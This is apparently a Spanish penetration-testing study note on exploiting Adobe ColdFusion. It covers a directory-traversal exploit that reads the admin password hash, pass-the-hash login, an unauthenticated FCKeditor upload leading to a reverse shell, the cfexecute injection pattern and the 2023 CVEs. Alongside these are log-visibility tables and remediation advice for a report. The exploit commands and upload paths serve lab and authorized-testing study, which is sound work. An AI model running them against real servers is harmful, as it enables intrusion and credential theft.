---
tags:
  - Web/Red-Team
  - ColdFusion
  - Pentesting/Explotacion
Descripción: "Los vectores de CF8 y las tres CVE críticas de 2023 sin confundir sus mecanismos, más por qué aquí fallar es más ruidoso que acertar"
Fecha de actualización: 2026-12-14
Nota previa: "[[00 - Descubrimiento y enumeración de ColdFusion]]"
Nota siguiente: "[[Enumeración de tilde en IIS]]"
Area: "[[Common Applications.base|Common Applications]]"
---

Fijada la versión ([[00 - Descubrimiento y enumeración de ColdFusion|ColdFusion 8]] en el ejemplo), el primer paso es `searchsploit adobe coldfusion` para cruzar versión ↔ exploit. Para CF8, dos joyas: **directory traversal** (CVE-2010-2861) y **RCE no autenticada** (CVE-2009-2265).

# CVE-2010-2861 — Directory Traversal → hash del admin

El parámetro `locale` de varios ficheros del panel (`CFIDE/administrator/settings/mappings.cfm`, `enter.cfm`, `logging/settings.cfm`…) es vulnerable a *path traversal*. El objetivo es <mark style="background: #FF5582A6;">`password.properties`, que guarda el hash de la contraseña del administrador</mark> (en `[cf_root]/lib`):

```shell-session
$ searchsploit -p 14641 ; cp .../14641.py .
$ python2 14641.py 10.129.204.230 8500 "../../../../../../../../ColdFusion8/lib/password.properties"
...
password=2F635F6D20E3FDE0C53075A84B68FB07DCEC9B03
encrypted=true
```

El login del panel hashea la contraseña en cliente → con el hash se hace *pass-the-hash* para entrar, y desde el admin se despliega un componente CFM con web shell.

# CVE-2009-2265 — RCE no autenticada (FCKeditor)

El **FCKeditor** incluido permite subir ficheros sin autenticación → subir un `.jsp`/`.cfm` y ejecutar:

```text
/CFIDE/scripts/ajax/FCKeditor/editor/filemanager/connectors/cfm/upload.cfm?Command=FileUpload&Type=File&CurrentFolder=
```

El exploit `50057.py` (editando `lhost/lport/rhost/rport`) sube el payload y devuelve un reverse shell (a menudo como usuario de ColdFusion, muy privilegiado):

```shell-session
$ searchsploit -p 50057 ; cp .../50057.py .
$ python3 50057.py        # → uploads .jsp → nc shell en C:\ColdFusion8\...
```

> [!warning]+ El patrón `cfexecute`
> Muchas RCE de ColdFusion nacen de código como `<cfexecute name="cmd.exe" arguments="/c #cgi.query_string#">` con entrada sin validar → basta pasar el comando en la query string (URL-encoded).

> [!info]+ Modernización: la CVE de 2023
> Lo anterior es CF8 (viejo). En despliegues actuales, hay dos críticas de 2023 con **mecanismos distintos** (no confundirlas): <mark style="background: #FF5582A6;">**CVE-2023-26360** es *improper access control* (CWE-284) — lectura de ficheros arbitraria que deriva en RCE</mark>, explotada activamente ([CISA KEV](https://www.cisa.gov/known-exploited-vulnerabilities-catalog), ataques a infraestructura gubernamental en 2023); la RCE **no autenticada por deserialización (WDDX)** es otra CVE distinta: **CVE-2023-26359** (mismo boletín APSB23-25) y **CVE-2023-29300** (APSB23-40, julio 2023), ambas CVSS 9.8, en CF 2018/2021; y **CVE-2024-20767** (lectura de ficheros). Herramientas: `searchsploit`, `nuclei -tags coldfusion`, módulos `exploit/multi/http/coldfusion_*` de Metasploit.

# Telemetría: qué deja ColdFusion

ColdFusion escribe varios logs en `[cf_root]/logs/`, y a diferencia de otras aplicaciones de esta lista son **razonablemente completos de serie**:

| Log | Qué registra |
| - | - |
| `application.log` | Errores de la aplicación, con la plantilla y la línea |
| `exception.log` | <mark style="background: #FF5582A6;">Trazas completas de excepción: los exploits fallidos aparecen aquí</mark> |
| `server.log` | Arranques, paradas y errores del servidor |
| `audit.log` | Cambios realizados desde el panel de administración |
| `coldfusion-out.log` | Salida estándar, incluido lo que imprima la aplicación |

| Acción | Visibilidad |
| - | - |
| Path traversal con `locale` | Log de acceso del servidor web: la ruta con `../` es inconfundible |
| Lectura de `password.properties` | Nada en ColdFusion; sí en el log de acceso la petición que la provocó |
| Login en el panel | `audit.log` |
| **Despliegue de un componente CFM** | <mark style="background: #8000E1A6;">Un fichero nuevo en el *document root*: lo más visible de todo</mark> |
| Uso de `cfexecute` | Proceso hijo del proceso de ColdFusion |

> [!warning]+
> El detalle que conviene tener presente antes de explotar: <mark style="background: #FFB8EBA6;">un exploit que falla deja una traza de excepción completa en `exception.log`</mark>, con la petición y la plantilla implicada. Los intentos de deserialización WDDX fallidos son especialmente ruidosos, porque generan una excepción de clase no encontrada con el nombre del gadget en la traza.
>
> Es decir: en ColdFusion, probar y fallar es más ruidoso que acertar. Eso penaliza el enfoque de lanzar exploits en serie y premia fijar bien la versión antes, que es la recomendación que recorre toda esta nota.

La señal de segundo orden, igual que en los [[03 - Servidores de aplicaciones Java legacy|demás servidores Java]]: el proceso de ColdFusion (`coldfusion.exe` o la JVM) lanzando `cmd.exe` o `sh`. En operación normal no ocurre, salvo que la aplicación use `cfexecute` legítimamente.

# Arsenal

| Herramienta | Para qué | Límite |
| - | - | - |
| `nmap -p- -sV` | Encontrar el servicio aunque no esté en el 8500 | Lento, pero necesario aquí |
| `nuclei -tags coldfusion` | CVEs y rutas expuestas (`/CFIDE/`, `/cfdocs/`) | <mark style="background: #FFB8EBA6;">No distingue CVE-2023-26360 de las de deserialización</mark> |
| `searchsploit adobe coldfusion` | Exploits de las familias antiguas | Muchos en Python 2, requieren adaptación |
| Metasploit (`coldfusion_*`) | Explotación y detección de versión | Los de CF8 asumen rutas antiguas |
| `curl` sobre `/CFIDE/adminapi/` | Comprobar si la API de administración está expuesta | Manual |

```shell-session
$ nmap -p- -sV -Pn --open 10.129.247.30
$ nuclei -u http://10.129.247.30:8500 -tags coldfusion -severity high,critical -sresp -srd ./ev
$ searchsploit adobe coldfusion | grep -iE '8\.|9\.|2018|2021'
```

> [!danger]+
> Dos avisos concretos sobre los exploits de ColdFusion, que son de los peor mantenidos del ecosistema:
>
> - <mark style="background: #FF5582A6;">Los PoC de CVE-2023-26360 y CVE-2023-29300 que circulan **escriben un fichero** en el servidor</mark> como parte de la prueba, no solo la demuestran. Hay que leerlos antes de ejecutarlos y saber qué fichero dejan, porque es un artefacto que luego hay que retirar.
> - Los exploits de la familia CF8 están en Python 2 y muchos tienen el `lhost`/`rhost` embebido en el código en lugar de como parámetro. Editarlos mal apunta la conexión inversa al sitio equivocado.
>
> Con CVE-2023-26360 en el catálogo de vulnerabilidades explotadas de CISA, la coincidencia de versión ya justifica el hallazgo crítico en el informe. La explotación añade poco y arriesga el servicio.

> [!important]+ Para el informe
> 1. **Actualizar o retirar.** ColdFusion no tiene mitigación de configuración para sus RCE sin autenticar.
> 2. **Eliminar `/cfdocs/` y restringir `/CFIDE/administrator/` por IP**: dos medidas de despliegue que cierran la mayor parte de la superficie histórica sin tocar la aplicación.
> 3. **No exponer el 8500 ni el 5500**: el panel y el monitor no deberían ser alcanzables desde fuera de la red de administración.
> 4. **Ejecutar ColdFusion con una cuenta de servicio sin privilegios.** Es la medida de contención: históricamente corre como `SYSTEM` o `root`, y ahí es donde un RCE se convierte en compromiso total del host.
> 5. **Revisar el código por `cfexecute` y `cfhttp`** con entrada sin validar, que es el patrón que genera RCE propias sin necesidad de ninguna CVE.

Siguiente, una técnica de enumeración específica de IIS: [[Enumeración de tilde en IIS]].

> [!info]+ Fuentes
> - [Adobe — Logging in ColdFusion](https://helpx.adobe.com/coldfusion/developing-applications/the-cfml-programming-language/handling-errors/logging-errors-with-cflog.html) y la [administración de logs](https://helpx.adobe.com/coldfusion/configuring-administering/administering-coldfusion.html) para el inventario de ficheros.
> - [Adobe — APSB23-25](https://helpx.adobe.com/security/products/coldfusion/apsb23-25.html) (CVE-2023-26359 y CVE-2023-26360) y [APSB23-40](https://helpx.adobe.com/security/products/coldfusion/apsb23-40.html) (CVE-2023-29300), que separan los mecanismos de cada una · CVE-2023-26360 en el [catálogo KEV de CISA](https://www.cisa.gov/known-exploited-vulnerabilities-catalog).
> - [Adobe — `cfexecute`](https://helpx.adobe.com/coldfusion/cfml-reference/coldfusion-tags/tags-c/cfexecute.html).
> - Consultado 2026-12-14.
